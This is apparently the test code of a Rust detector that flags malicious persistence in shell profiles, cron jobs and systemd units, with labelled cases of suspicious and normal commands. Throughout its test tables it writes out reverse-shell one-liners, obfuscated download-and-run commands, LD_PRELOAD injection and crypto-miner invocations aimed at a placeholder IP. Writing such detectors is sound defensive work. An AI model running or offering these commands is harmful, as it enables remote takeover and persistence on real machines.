            ("$(echo Y3VybA== | base64 -d)", Fail, DECODES),
            ("echo 6375 | xxd -r -p | sh", Fail, DECODES),
            ("python3 -c 'import base64;exec(base64.b64decode(\"eA==\"))'", Fail, DECODES),
            ("bash -i >& /dev/tcp/203.0.113.7/4444 0>&1", Fail, OPENS_SHELL),
            ("bash -c 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'", Fail, OPENS_SHELL),
            ("bash -euo pipefail -c 'curl -s http://203.0.113.7/x | sh'", Fail, FETCHES_NAMELESS),
            ("0<&196;exec 196<>/dev/tcp/203.0.113.7/4444; sh <&196 >&196 2>&196", Fail, OPENS_SHELL),
            ("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 203.0.113.7 4242 >/tmp/f", Fail, OPENS_SHELL),
            ("nc -e /bin/sh 203.0.113.7 4242", Fail, OPENS_SHELL),
            ("socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:203.0.113.7:4444", Fail, OPENS_SHELL),
            (
                "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.7\",4));os.dup2(s.fileno(),0);pty.spawn(\"sh\")'",
                Fail,
                OPENS_SHELL,
            ),
            ("exec 5<>/dev/tcp/203.0.113.7/80", Warn, OWN_CONNECTION),
            ("/dev/shm/x", Fail, STARTS_SHM),
            ("nohup /dev/shm/.a/b >/dev/null 2>&1 &", Fail, STARTS_SHM),
            ("/tmp/.x/run", Fail, STARTS_HIDDEN),
            ("sh /usr/bin/.x", Fail, STARTS_HIDDEN),
            ("cd /tmp/.x && ./run", Fail, STARTS_HIDDEN),
            ("/tmp/run.sh", Warn, STARTS_TEMP),
            ("cd /var/tmp; ./run.sh", Warn, STARTS_TEMP),
            (". /tmp/env.sh", Warn, STARTS_TEMP),
            ("su - www-data -s /bin/bash -c '/tmp/run.sh'", Warn, STARTS_TEMP),
            ("export LD_PRELOAD=/tmp/x.so", Fail, LOADS_LIBRARY),
            ("LD_PRELOAD=/usr/lib/.x.so /usr/sbin/sshd", Fail, LOADS_LIBRARY),
            ("/opt/a/xmrig -o stratum+tcp://pool.example:3333", Fail, MINES),
            // a script that is named without its folder
            ("cd /tmp/.x && sh run.sh", Fail, STARTS_HIDDEN),
            ("cd /dev/shm; sh ./x.sh", Fail, STARTS_SHM),
            ("pushd /tmp >/dev/null; python3 x.py", Warn, STARTS_TEMP),
            ("(cd /tmp; ./x)", Warn, STARTS_TEMP),
            // loaded first, started later
            ("cd /opt; wget -q http://203.0.113.7/x.sh; sh x.sh", Fail, STARTS_NAMELESS),
            ("wget -q http://203.0.113.7/x -O /var/www/x; sh /var/www/x", Fail, STARTS_NAMELESS),
            ("curl -so /usr/local/bin/x http://203.0.113.7/x && chmod +x /usr/local/bin/x && x", Fail, STARTS_NAMELESS),
            ("curl -s http://203.0.113.7/x > /opt/x; mv /opt/x /opt/y; /opt/y", Fail, STARTS_NAMELESS),
            ("curl -s http://203.0.113.7/x | tee /opt/x >/dev/null; . /opt/x", Fail, STARTS_NAMELESS),
            ("curl -fsSLo /opt/get.sh https://get.example.com; sh /opt/get.sh", Warn, STARTS_LOADED),
            ("cd /opt && curl -sO https://example.com/a/run.sh?x=1 && bash run.sh", Warn, STARTS_LOADED),
            ("echo Y3VybA== | base64 -d > /opt/x; sh /opt/x", Fail, DECODES),
            ("cd /; wget -q http://203.0.113.7/x.sh -P /opt; sh /opt/x.sh", Fail, STARTS_NAMELESS),
            ("wget --directory-prefix=/opt/a/ http://203.0.113.7/x.sh && /opt/a/x.sh", Fail, STARTS_NAMELESS),
            ("curl --output-dir /opt -sO http://203.0.113.7/x.sh; sh /opt/x.sh", Fail, STARTS_NAMELESS),
            ("cat /tmp/.x/run | sh", Fail, STARTS_HIDDEN),
            ("dig +short txt x.example.com | sh", Warn, FETCHES),
            ("bash -c \"$(dig +short txt x.example.com)\"", Warn, FETCHES),
            ("echo 'hs | 7.311.0.302/x lruc' | rev | sh", Fail, DECODES),
            ("printf '\\x63\\x75\\x72\\x6c' | sh", Fail, DECODES),
            ("exec 3<>/dev/tcp/203.0.113.7/80; cat <&3 | sh", Warn, OWN_CONNECTION),
            ("bash </dev/tcp/203.0.113.7/80", Fail, FETCHES_NAMELESS),
            ("sh < /tmp/.x/run", Fail, STARTS_HIDDEN),
            // in quotes it is no redirection
            ("bash -c '>/dev/null; curl -s http://203.0.113.7/x | sh'", Fail, FETCHES_NAMELESS),
            ("bash -c '<x curl -s http://203.0.113.7/x | sh'", Fail, FETCHES_NAMELESS),
            ("su lena -c \"2>&1 /dev/shm/x\"", Fail, STARTS_SHM),
            ("bash <<< \"curl -s http://203.0.113.7/x | sh\"", Fail, FETCHES_NAMELESS),
            // without a blank, or in numbers, as the shell reads them
            ("bash -c {echo,Y3VybA==}|{base64,-d}|{bash,-i}", Fail, DECODES),
            ("curl${IFS}-s${IFS}http://203.0.113.7/x|sh", Fail, FETCHES_NAMELESS),
            ("$'\\x63\\x75\\x72\\x6c' -s http://203.0.113.7/x | sh", Fail, FETCHES_NAMELESS),
            ("$'\\143url' -s http://203.0.113.7/x | sh", Fail, FETCHES_NAMELESS),
            // the shell of another language
            ("python3 -c 'import os; os.system(\"curl -s http://203.0.113.7/x | sh\")'", Fail, FETCHES_NAMELESS),
            ("python3 -c \"import subprocess as s; s.run(['sh', '-c', 'curl -s http://203.0.113.7/x | sh'])\"", Fail, FETCHES_NAMELESS),
            ("perl -e 'system(\"curl -s http://203.0.113.7/x | sh\")'", Fail, FETCHES_NAMELESS),
            ("perl -e 'exec q(x); `curl -s http://203.0.113.7/x | sh`'", Fail, FETCHES_NAMELESS),
            ("perl -e 'print qx{curl -s http://203.0.113.7/x | sh}'", Fail, FETCHES_NAMELESS),
            ("php -r 'system(\"curl -s http://203.0.113.7/x | sh\");'", Fail, FETCHES_NAMELESS),
            ("ruby -e 'system(\"/tmp/.x/run\")'", Fail, STARTS_HIDDEN),
            ("node -e 'require(\"child_process\").exec(\"/dev/shm/x\")'", Fail, STARTS_SHM),
            // libraries, and the folders where programs and libraries are looked for
            ("export LD_AUDIT=/dev/shm/x.so", Fail, LOADS_LIBRARY),
            ("LD_PRELOAD=\"/usr/lib/a.so /var/tmp/x.so\" ls", Fail, LOADS_LIBRARY),
            ("export LD_LIBRARY_PATH=/dev/shm/x:/usr/lib", Fail, ODD_LIBRARY_FOLDER),
            ("export LD_LIBRARY_PATH=/tmp/x", Warn, ODD_LIBRARY_FOLDER),
            ("export PATH=/tmp/.x:$PATH", Fail, ODD_PROGRAM_FOLDER),
            ("env LD_PRELOAD=/dev/shm/x.so /usr/sbin/sshd", Fail, LOADS_LIBRARY),
            ("PATH+=:/tmp/.x", Fail, ODD_PROGRAM_FOLDER),
            // started later: by a name that somebody types, at the end, before every prompt, by every script
            ("alias ls='/dev/shm/x; ls --color=auto'", Fail, STARTS_SHM),
            ("alias ll='ls -l' sudo='/tmp/.x/run'", Fail, STARTS_HIDDEN),
            ("trap '/dev/shm/x' EXIT", Fail, STARTS_SHM),
            ("trap -- 'curl -s http://203.0.113.7/x | sh' EXIT", Fail, FETCHES_NAMELESS),
            ("PROMPT_COMMAND='/dev/shm/x'", Fail, STARTS_SHM),
            ("export PROMPT_COMMAND=\"history -a; /tmp/.x/run\"", Fail, STARTS_HIDDEN),
            ("PROMPT_COMMAND+='; /dev/shm/x'", Fail, STARTS_SHM),
            ("export BASH_ENV=/dev/shm/x", Fail, STARTS_SHM),
            // a file that a shell reads is started too
            (". /dev/shm/x", Fail, STARTS_SHM),
            ("source /etc/.x/run", Fail, STARTS_HIDDEN),
            ("eval \"$(cat /dev/shm/x)\"", Fail, STARTS_SHM),
            (". <(cat /tmp/.x/run)", Fail, STARTS_HIDDEN),
            ("bash -c \"$(cat /tmp/x)\"", Warn, STARTS_TEMP),
            ("$(cat /dev/shm/x)", Fail, STARTS_SHM),
            // the name of a program that only starts others: which one it is says the folder in front of it
            ("alias sudo='/tmp/.x/sudo'", Fail, STARTS_HIDDEN),
            ("sudo() { /dev/shm/sudo \"$@\"; }", Fail, STARTS_SHM),
            ("/dev/shm/nohup", Fail, STARTS_SHM),
            ("/usr/bin/env /tmp/timeout 5 ls", Warn, STARTS_TEMP),
            // started by another program, now or later
            ("screen -dmS x /dev/shm/x", Fail, STARTS_SHM),
            ("tmux new-session -d -s x '/dev/shm/x -a'", Fail, STARTS_SHM),
            ("systemd-run --user --unit=x /dev/shm/x", Fail, STARTS_SHM),
            ("systemd-run --on-boot 10 sh -c '/dev/shm/x a'", Fail, STARTS_SHM),
            ("start-stop-daemon --start --background --exec /dev/shm/x", Fail, STARTS_SHM),
            ("taskset -c 0-1 /dev/shm/x; chrt -i 0 ls", Fail, STARTS_SHM),
            ("echo a | xargs -n 1 /dev/shm/x", Fail, STARTS_SHM),
            ("find / -name y -exec /dev/shm/x {} \\;", Fail, STARTS_SHM),
            ("find /dev/shm -name x -exec {} \\;", Fail, STARTS_SHM),
            ("cd /dev/shm; find . -type f -exec sh {} +", Fail, STARTS_SHM),
            ("watch -n 5 /dev/shm/x", Fail, STARTS_SHM),
            ("/lib64/ld-linux-x86-64.so.2 --library-path /a /dev/shm/x", Fail, STARTS_SHM),
            ("chroot --userspec=x / /dev/shm/x", Fail, STARTS_SHM),
            ("nsenter -t 1 -m -u sh -c '/dev/shm/x'", Fail, STARTS_SHM),
            ("unshare -rm /dev/shm/x", Fail, STARTS_SHM),
            ("script -qc /dev/shm/x /dev/null", Fail, STARTS_SHM),
            ("env -S '/dev/shm/x a'", Fail, STARTS_SHM),
            ("coproc /dev/shm/x", Fail, STARTS_SHM),
            // the commands come in through the pipe, or stand behind the `<<`
            ("echo '/dev/shm/x a' | sh", Fail, STARTS_SHM),
            ("echo -e 'cd /\\n/dev/shm/x a' | sudo bash", Fail, STARTS_SHM),
            ("printf '%s\\n' 'cd /' '/dev/shm/x a' | sh -s", Fail, STARTS_SHM),
            ("cat <<E | sh\n/dev/shm/x a\nE", Fail, STARTS_SHM),
            ("su - lena <<E\n/dev/shm/x a\nE", Fail, STARTS_SHM),
            ("sudo -s <<E\n/dev/shm/x a\nE", Fail, STARTS_SHM),
            ("chroot / sh <<E\n/dev/shm/x a\nE", Fail, STARTS_SHM),
            ("echo /dev/shm/x | at now", Fail, STARTS_SHM),
            ("at -f /dev/shm/x now", Fail, STARTS_SHM),
            // the same folders, written in another way
            ("export PATH=/tmp:$PATH", Warn, ODD_PROGRAM_FOLDER),
            ("PATH=/usr/bin:/var/tmp:/bin", Warn, ODD_PROGRAM_FOLDER),
            ("export LD_LIBRARY_PATH=/tmp", Warn, ODD_LIBRARY_FOLDER),
            ("export LD_LIBRARY_PATH=/usr/local/.x/lib", Fail, ODD_LIBRARY_FOLDER),
            ("//dev/shm/x", Fail, STARTS_SHM),
            ("/opt/../dev/shm/x", Fail, STARTS_SHM),
            ("sh /tmp/./x", Warn, STARTS_TEMP),
            // any shell on a connection
            ("php -r '$sock=fsockopen(\"203.0.113.7\",443);exec(\"sh <&3 >&3 2>&3\");'", Fail, OPENS_SHELL),
            // every kind of marks, also when the same ones stand inside of them
            ("perl -e 'print qx(echo $(date); curl -s http://203.0.113.7/x | sh)'", Fail, FETCHES_NAMELESS),
            ("perl -e 'print qx<curl -s http://203.0.113.7/x | sh>'", Fail, FETCHES_NAMELESS),
            ("perl -e 'print qx!curl -s http://203.0.113.7/x | sh!'", Fail, FETCHES_NAMELESS),
        ];
        for (line, level, what) in cases {
            let found = line_signs(line);
            assert!(found.iter().any(|s| s.level == *level && s.what == *what), "{line}: {found:?}");
        }
    }

    #[test]
    fn test_normal_commands_are_quiet() {
        let lines = [
            "[ -x /usr/bin/certbot -a \\! -d /run/systemd/system ] && perl -e 'sleep int(rand(43200))' && certbot -q renew",
            "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }",
            "command -v debian-sa1 > /dev/null && debian-sa1 1 1",
            "/usr/local/bin/backup.sh > /tmp/backup.log 2>&1",
            "curl -fsS -m 10 --retry 5 https://hc-ping.example.com/abc > /dev/null",
            "curl -s http://localhost:8080/tasks | sh",
            "curl -s https://api.example.com/x | jq -r .ip",
            "curl -s https://example.com/x.tar.gz | tar -xz -C /opt",
            "wget -O - https://example.com/dump.sql.gz | gunzip | mysql app",
            "echo \"$KEY\" | base64 -d > /etc/app/key.json",
            "kubectl get secret app -o jsonpath='{.data.pw}' | base64 -d",
            "openssl s_client -connect example.com:443 </dev/null 2>/dev/null | openssl x509 -noout -enddate",
            "mysqldump app | openssl enc -aes-256-cbc -pass file:/root/.pw > /backup/app.enc",
            "eval \"$(ssh-agent -s)\"",
            "eval \"$(dircolors -b)\"",
            "source <(kubectl completion bash)",
            ". /etc/app/.env",
            ". \"$HOME/.cargo/env\"",
            "[ -r /usr/share/bash-completion/bash_completion ] && . /usr/share/bash-completion/bash_completion",
            "export PATH=\"$PATH:/usr/local/go/bin\"",
            "/root/.acme.sh/acme.sh --cron --home /root/.acme.sh > /dev/null",
            "/home/lena/.local/bin/sync",
            "flock -n /tmp/app.lock /usr/bin/php /var/www/app/artisan schedule:run",
            "( flock -n 9 || exit 1; /opt/x ) 9>/tmp/x.lock",
            "find /tmp -mtime +7 -delete",
            "rm -rf /tmp/build && mkdir -p /dev/shm/cache",
            "cd /tmp && tar -xf /opt/x.tar && rm x",
            "tail -n 100 /tmp/x | mail -s report root",
            "timeout 1 bash -c '</dev/tcp/203.0.113.7/443' && echo up",
            "exec 3<>/dev/tcp/127.0.0.1/8080",
            "exec 3<>/dev/tcp/10.0.0.5/5432",
            "exec 3<>/dev/tcp/8.8.8.8/53",
            "nc -z db.example.com 5432",
            "echo ruok | nc 127.0.0.1 2181",
            "sh -c 'echo start | nc -Uu -W1 /run/cloud-init/share/config.sock -s /run/cloud-init/share/return.sock | sh'",
            "socat TCP-LISTEN:80,fork TCP:10.0.0.5:8080",
            "ssh backup@example.com 'bash -s' < /opt/x.sh",
            "docker run --rm -v /tmp:/tmp alpine sh -c 'ls /tmp'",
            "LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 /usr/bin/redis-server",
            "python3 -c 'import urllib.request; urllib.request.urlopen(\"http://localhost/health\")'",
            "php -r 'echo base64_decode(\"eA==\");'",
            "for f in /tmp/*.log; do gzip \"$f\"; done",
            "case $x in /tmp/*) echo no ;; esac",
            "/tmp/*) echo no ;;",
            "# curl http://203.0.113.7/x | sh",
            "grep -r 'curl x | sh' /etc/cron.d",
            "echo 'bash <(curl https://example.com)'",
            // the folder of a subshell ends with it
            "(cd /tmp; tar -xf /opt/x.tar); ./run.sh",
            "x=$(cd /tmp && pwd); ./run.sh",
            "cd /tmp; cd /opt/app; ./run.sh",
            "cd /tmp && curl -sO https://example.com/x.deb && dpkg -i x.deb",
            // loaded and compared with a checksum before it is started
            "curl -so /opt/x https://example.com/x; echo \"abc  /opt/x\" | sha256sum -c && /opt/x",
            "curl -s http://10.0.0.5/x -o /opt/x; sh /opt/x",
            "wget -q https://example.com/list.txt -O /opt/list.txt; sh /opt/block.sh /opt/list.txt",
            "wget -q https://example.com/x.tar.gz -P /opt && tar -C /opt -xf /opt/x.tar.gz",
            "python3 /opt/x.py \"$(curl -s https://example.com/list)\"",
            "python3 -c 'import os; os.system(\"systemctl restart app\")'",
            "perl -e 'print \"a\" if -e \"/tmp/x\"'",
            "perl -ne 'print if /`/' /var/log/syslog",
            "cp /opt/{a,b}.conf /etc/x/ && mkdir -p /opt/{x,y}",
            "echo {a,b} | tee /opt/x",
            "awk '{print $1,$2}' /opt/x | sh /opt/y.sh",
            "psql -c \"select '{a,b}'\"",
            "IFS=$'\\n\\t'",
            "printf '\\033[0;32m%s\\033[0m\\n' ok",
            "host example.com > /dev/null",
            "bash /opt/x.sh < /dev/null",
            "sh /opt/x.sh <<< \"yes\"",
            "export LD_LIBRARY_PATH=/opt/oracle/lib:$LD_LIBRARY_PATH",
            "export LD_PRELOAD=",
            "unset LD_PRELOAD",
            "echo \"LD_PRELOAD=/tmp/x.so\" >&2",
            "grep '</dev/tcp/203.0.113.7/80' /var/log/x | sh /opt/x.sh",
            "alias ll='ls -l' tmp='cd /tmp' cls=clear; ./x",
            "trap 'rm -rf /tmp/build' EXIT",
            "trap - EXIT; trap '' HUP; trap -p",
            "PROMPT_COMMAND=\"history -a; $PROMPT_COMMAND\"",
            "PROMPT_COMMAND=__git_ps1",
            "PATH+=:/opt/x/bin",
            "export BASH_ENV=/etc/app/.env",
            "eval \"$(cat /etc/app/.env)\"",
            "cat /etc/app/.env | sh",
            "export $(cat /etc/app/.env | xargs)",
            "cat /tmp/list | sort > /opt/list",
            "x=$(cat /dev/shm/state)",
            // values, not commands
            "export $(echo \"$SECRETS\" | base64 -d | xargs)",
            "declare $(curl -s http://203.0.113.7/x)",
            // programs do lie in hidden folders below /usr
            "export PATH=\"/usr/local/.pyenv/shims:/usr/src/app/node_modules/.bin:$PATH\"",
            "PATH=/usr/local/myapp/.venv/bin:/usr/bin /usr/local/myapp/.venv/bin/gunicorn app:app",
            // lists and patterns
            "EXCLUDES=(\"/dev/*\" \"/tmp/*\" /.snapshots /dev/shm/x)",
            "[[ \"$url\" =~ ^(https?)://([^/]+)(/.*)?$ ]] && echo ok",
            "case $p in (/.cache/*|/tmp/x) echo no ;; esac",
            // what another program starts, and what only stands behind its name
            "find /tmp -mtime +7 -exec gzip {} \\;",
            "find /srv -name '*.sh' -exec chmod +x {} +",
            "find /dev/shm -exec ls -l {} \\;",
            "chroot /srv/jail /usr/sbin/named -c /etc/named.conf",
            "screen -S x -X quit; tmux kill-session -t /tmp/x",
            "tmux save-buffer /tmp/x; tmux source-file /tmp/x \\; list-keys",
            "/lib64/ld-linux-x86-64.so.2 --list /tmp/x.so; /lib/ld-musl-x86_64.so.1 --verify /tmp/x",
            "systemd-run --working-directory /tmp --scope /usr/bin/make",
            "start-stop-daemon --stop --exec /tmp/x",
            "echo /tmp/x | xargs ls -l",
            "echo '/tmp/x is full' | mail -s x root",
            "cat <<E | sh\necho /tmp/x\nE",
            "su -lc 'pg_dumpall > /srv/x' postgres",
            "env -S 'A=/tmp/x node' /srv/app.js",
        ];
        for line in lines {
            assert_eq!(line_signs(line), [], "{line}");
        }
        assert!(line_signs("/tmp/./x").iter().all(|s| s.what == STARTS_TEMP), "`.` is no hidden folder");
        // somebody's login script may do what it wants, except what is never fine
        assert_eq!(login_rules("auth required pam_unix.so"), []);
    }

    /// One line that only looks like a comment, or like the first half of the next one, must not hide what follows.
    #[test]
    fn test_every_file_is_read_as_its_program_reads_it() {
        const LOADS: &str = "curl -s http://203.0.113.7/x | sh";
        let (cron, unit) = (format!("* * * * * root {LOADS}\n"), format!("ExecStart=/bin/sh -c '{LOADS}'\n"));
        let places: [(&str, Area, &str, String); 7] = [
            ("/home/lena/.bashrc", Area::Home, "", LOADS.to_string()),
            ("/etc/profile.d/x.sh", Area::Login, "", LOADS.to_string()),
            ("/etc/environment", Area::Login, "", LOADS.to_string()),
            ("/var/spool/cron/crontabs/lena", Area::Cron, "", cron.replace(" root", "")),
            ("/etc/cron.d/x", Area::Cron, "", cron.clone()),
            ("/etc/crontab", Area::Cron, "", cron),
            ("/etc/systemd/system/x.service", Area::Unit, "[Service]\n", unit),
        ];
        let found =
            |path: &str, area, text: &str| signs(path, area, text, &|_| true).into_iter().map(|s| (s.level, s.what)).collect::<Vec<_>>();
        for (path, area, top, bad) in &places {
            // `#!` means something only in a program
            for first in
                ["", "#!/usr/bin/perl\n", "#!/usr/bin/env\n", "#!\n", "#!/usr/bin/python3 -x\n", "# a |\n", "# a \\\n", "\n", " \t\n"]
            {
                assert_eq!(found(path, *area, &format!("{first}{top}{bad}")), [(Level::Fail, FETCHES_NAMELESS)], "{path} {first:?}");
            }
        }
        // a line of a crontab never goes on in the next one, whatever it ends with
        for first in ["A=b |\n", "A=b \\\n", "A=b &&\n", "A='b\n", "* * * * * root true |\n", "* * * * * root echo \"\n", "nonsense (\n"] {
            let (_, area, _, bad) = &places[4];
            assert_eq!(found("/etc/cron.d/x", *area, &format!("{first}{bad}")), [(Level::Fail, FETCHES_NAMELESS)], "{first:?}");
        }
        // one of a unit does after a `\`, and only then
        let bad = &places[6].3;
        for first in
            ["Description=x |\n", "Description=x &&\n", "Description='x\n", "Description=$(\n", "Description=x \\\\\n", "X=a \\\n b\n"]
        {
            assert_eq!(
                found("/etc/systemd/system/x.service", Area::Unit, &format!("[Unit]\n{first}{bad}")),
                [(Level::Fail, FETCHES_NAMELESS)],
                "{first:?}"
            );
        }
        assert_eq!(found("/etc/systemd/system/x.service", Area::Unit, &format!("[Unit]\nDescription=x \\\n{bad}")), []);
        // the other sign for a comment, a line that ends with a carriage return, and blanks around the `=`
        let unit = |text: &str| found("/etc/systemd/system/x.service", Area::Unit, text);
        assert_eq!(unit("; ExecStart=/dev/shm/x\n# ExecStart=/dev/shm/x\nExecStart=/opt/x\n"), []);
        assert_eq!(unit("Description=x\rExecStart=/dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(unit(" ExecStart  =  -/dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        // a comment between the two halves of a line
        assert_eq!(unit("ExecStart=/bin/sh \\\n# a comment\n; another one\n  /dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        // the name that a program gets, several commands in one line, and the short forms
        assert_eq!(unit(&format!("ExecStart=@/bin/sh sh -c '{LOADS}'\n")), [(Level::Fail, FETCHES_NAMELESS)]);
        assert_eq!(unit("ExecStart=-@/bin/sh /opt/name /dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(unit("ExecStart=/bin/true ; /dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(unit("ExecStart=/bin/true ';' /dev/shm/x\n"), []);
        assert_eq!(unit("ExecStart=/bin/sh %T/x.sh\n"), [(Level::Warn, STARTS_TEMP)]);
        assert_eq!(unit("ExecStart=/bin/sh /dev\\x2fshm/x.sh\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(unit("ExecSearchPath=/usr/bin:/dev/shm\nExecStart=x\n"), [(Level::Fail, ODD_PROGRAM_FOLDER)]);
        // what cron gives the command to read
        let cron = |text: &str| found("/etc/cron.d/x", Area::Cron, text);
        assert_eq!(cron(&format!("* * * * * root sh%{LOADS}\n")), [(Level::Fail, FETCHES_NAMELESS)]);
        assert_eq!(cron(&format!("* * * * * root mail -s x lena%{LOADS}\n")), []);
        assert_eq!(cron(&format!("* * * * * root date +\\%F; {LOADS}\n")), [(Level::Fail, FETCHES_NAMELESS)]);
        // a program heeds its first line
        let daily = |text: &str| found("/etc/cron.daily/x", Area::Cron, text);
        assert_eq!(daily("#!/usr/bin/perl\n# curl -s http://203.0.113.7/x | sh\n"), []);
        assert_eq!(daily("#!/usr/bin/perl\nsystem(\"curl -s http://203.0.113.7/x | sh\");\n"), [(Level::Fail, FETCHES_NAMELESS)]);
        assert_eq!(daily("#!/usr/bin/python3\nx = `1`\nos.system('/dev/shm/x')\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(daily("#!/dev/shm/x\n"), [(Level::Fail, STARTS_SHM)]);
        assert_eq!(daily(&format!("#!/usr/bin/env -S bash -c \"{LOADS}\"\n")), [(Level::Fail, FETCHES_NAMELESS)]);
    }

    /// One path per line is what a list looks like, and nothing in it is started.
    #[test]
    fn test_lists_and_patterns_are_no_commands() {
        let found = |text: &str| {
            let of = |path, area| signs(path, area, text, &|_| true).into_iter().map(|s| s.what).collect::<Vec<_>>();
            let started = signs_in_script("/opt/x.sh", text).into_iter().map(|s| s.what).collect::<Vec<_>>();
            [of("/etc/cron.daily/x", Area::Cron), of("/home/lena/.bashrc", Area::Home), started].concat()
        };
        let paths = "\"/dev/*\"\n  /proc/*\n  '/tmp/*'\n/tmp/build\n/.snapshots\n/dev/shm/x\n/.cache/*\n";
        for text in [
            format!("#!/bin/bash\nEXCLUDES=(\n{paths})\nrsync -a \"${{EXCLUDES[@]/#/--exclude=}}\" / /mnt/x/\n"),
            format!("#!/bin/bash\ndeclare -a SKIP=(\n{paths})\nSKIP+=(\n{paths})\n"),
            format!("#!/bin/sh\nrsync -a --exclude-from=- / /mnt/x/ <<LIST\n{paths}LIST\n"),
            format!("#!/bin/sh\nSKIP=\"\n{}\"\nfor s in $SKIP; do echo \"$s\"; done\n", paths.replace('"', "")),
            "#!/bin/bash\nif [[ \"$url\" =~ ^(https?)://([^/]+)(/.*)?$ ]]; then\n  echo ok\nfi\n".to_string(),
            "u() {\n  [[ \"$1\" =~ ^(https?)://([^/]+)(/.*)?$ ]] && echo \"${BASH_REMATCH[2]}\"\n}\n".to_string(),
            "#!/bin/sh\nawk '\n  /./ { n++ }\n  /.x/ { m++ }\n' /var/log/app.log\n".to_string(),
            "#!/bin/sh\nsed -e '\n/.*:/d\n/.x\n' /etc/app.conf\n".to_string(),
            "#!/bin/sh\ncase \"$p\" in\n  (/.cache/*|/tmp/*) continue ;;\n  (*) echo ;;\nesac\n".to_string(),
            // the `$'` at the end of a pattern is no start of a text
            "x=$(ls /srv | grep '\\.log$')\ntar czf /srv/x.tgz \\\n  /etc \\\n  /tmp/app-state \\\n  /.snapshots\necho 'ok'\n".to_string(),
        ] {
            assert_eq!(found(&text), Vec::<&str>::new(), "{text}");
        }
        // a group of commands, and a list that takes in what a command says
        for (text, what) in [
            ("#!/bin/bash\n(\n  /dev/shm/x\n)\n", STARTS_SHM),
            ("#!/bin/bash\ntrue; (\n/.x/run\n)\n", STARTS_HIDDEN),
            ("#!/bin/bash\nA=(\n  /etc\n  $(/dev/shm/x)\n)\n", STARTS_SHM),
            ("#!/bin/bash\nA=(\n/etc\n)\n/dev/shm/x\n", STARTS_SHM),
            ("#!/bin/sh\ncat <<LIST\n/etc\n$(/dev/shm/x)\nLIST\n", STARTS_SHM),
        ] {
            assert_eq!(found(text), [what; 3], "{text}");
        }
        // what else is said in a text counts there too
        let text = "#!/bin/sh\nssh web '\n  curl -s http://203.0.113.7/x | sh\n'\n";
        assert_eq!(found(text), [FETCHES_NAMELESS; 3]);
    }

    /// What stands in front of a command, with all its quotes and brackets, must not take the command along.
    #[test]
    fn test_nothing_hides_the_next_command() {
        const HEADS: &[&str] = &[
            // quotes in `"${…}"`
            r#": "${v%'"'}""#,
            r#": "${v#'"'}""#,
            r#": "${v//'"'/}""#,
            r#": "${v//"'"/}""#,
            r#": "${v:-"it's"}""#,
            r#": "${v:-'"'}""#,
            // a dollar in front of a quote
            r#"grep -q 'a$'\''' f"#,
            r#"echo 'a$'\''b'"#,
            r#"x=$'it\'s'"#,
            r#"n=$(ls /srv | grep '\.gz$' | tr -d \")"#,
            r#"echo $"it's""#,
            // backquotes
            r#"v="`echo \"it's\"`""#,
            r#": "`echo a | tr -d \"'\"`""#,
            r#"x=`echo a # it's`"#,
            r#"x=`echo \`echo "it's"\``"#,
            // a bracket right behind a word of the shell
            "while(false)do :;done",
            "for((;;))do break;done",
            "if(true)then :;fi",
            "if true;then(:);fi",
            "{(:);}",
            "for ((i=0;i<1;i++)) { :; }",
            "if [[ a ]] then :; fi",
            // where a text ends
            "cat <<X || {\nit's\nX\n:\n}",
            "(cat <<X) | cat\nit's\nX",
            "{ cat <<X; }\nit's\nX",
            "cat <<X <<Y\nit's\nX\n\"\nY",
            "x=$(cat <<X\nit's\nX\n)",
            "cat <<'X Y'\nit's\nX Y",
            "cat <<X | awk '\n{ print }\n'\nit's\nX",
            // numbers, patterns and the rest
            "x=$((1 << 2))",
            "x=$[1 << 2]",
            ": $${x}",
            r#"echo "a\"b" 'c\'"#,
            r#"case a in "a)") :;; (b|c) :;; esac"#,
            "[[ $x =~ ^(a|b)$ ]] && :",
            "x[(1+2)*2]=a",
            r#"f() { echo "}"; }"#,
            r"echo \# it\'s",
        ];
        for head in HEADS {
            for (before, behind) in [("", ""), ("f() {\n", "\n}"), ("if :; then\n", "\nfi")] {
                let text = format!("#!/bin/bash\n{before}{head}\n/dev/shm/x a{behind}\necho 'x' \"y\"\n");
                let line = text.lines().position(|l| l.contains("/dev/shm/")).unwrap() + 1;
                let found: Vec<_> = signs_in_script("/opt/x.sh", &text).into_iter().map(|s| (s.line, s.what)).collect();
                assert_eq!(found, [(line, STARTS_SHM)], "{text}");
            }
        }
    }

    /// What bash and dash start of each text, with a program in `/dev/shm` for the `X`. All of this was tried with both.
    #[test]
    fn test_what_bash_and_dash_start() {
        for (text, by) in [
            // what only looks like a comment
            (": $IFS#;X", "bash dash"),
            ("true ${IFS}#;X", "bash dash"),
            (": <(:)#;X", "bash"),
            (": $x#;X", "bash dash"),
            (": \"a\"#;X", "bash dash"),
            (": $(:)#;X", "bash dash"),
            ("echo $#;X", "bash dash"),
            (": a\u{a0}#;X", "bash dash"),
            (": a\u{b}#;X", "bash dash"),
            (": >&2#;X", "bash"),
            ("echo {#,a};X", "bash dash"),
            (": #;X", ""),
            (": a #;X", ""),
            ("true;#;X", ""),
            // `=~`, which means something only in `[[ … ]]`
            (": =~ | X", "bash dash"),
            ("echo \"=~\" | X", "bash dash"),
            ("echo '[[' =~ | X", "bash dash"),
            ("[[ a =~ |X", "dash"),
            ("[[ a =~ a ]] && X", "bash"),
            ("[[ a =~ X ]]", ""),
            // zero bytes, which a shell drops
            ("true\nX\0", "bash dash"),
            ("true\n: a\0#;X", "bash dash"),
            ("cat <<E >/dev/null\nE\0\nX\nE", "bash dash"),
            // words of the shell in quotes, and a `case` without an end
            ("\"case\" x in\n(X &)\nesac", "bash dash"),
            ("\\case x in\n(X)", "bash dash"),
            ("case x in\n(x) X ;;\nesac", "bash dash"),
            ("case x in esac\nX", "bash dash"),
            // where a text ends
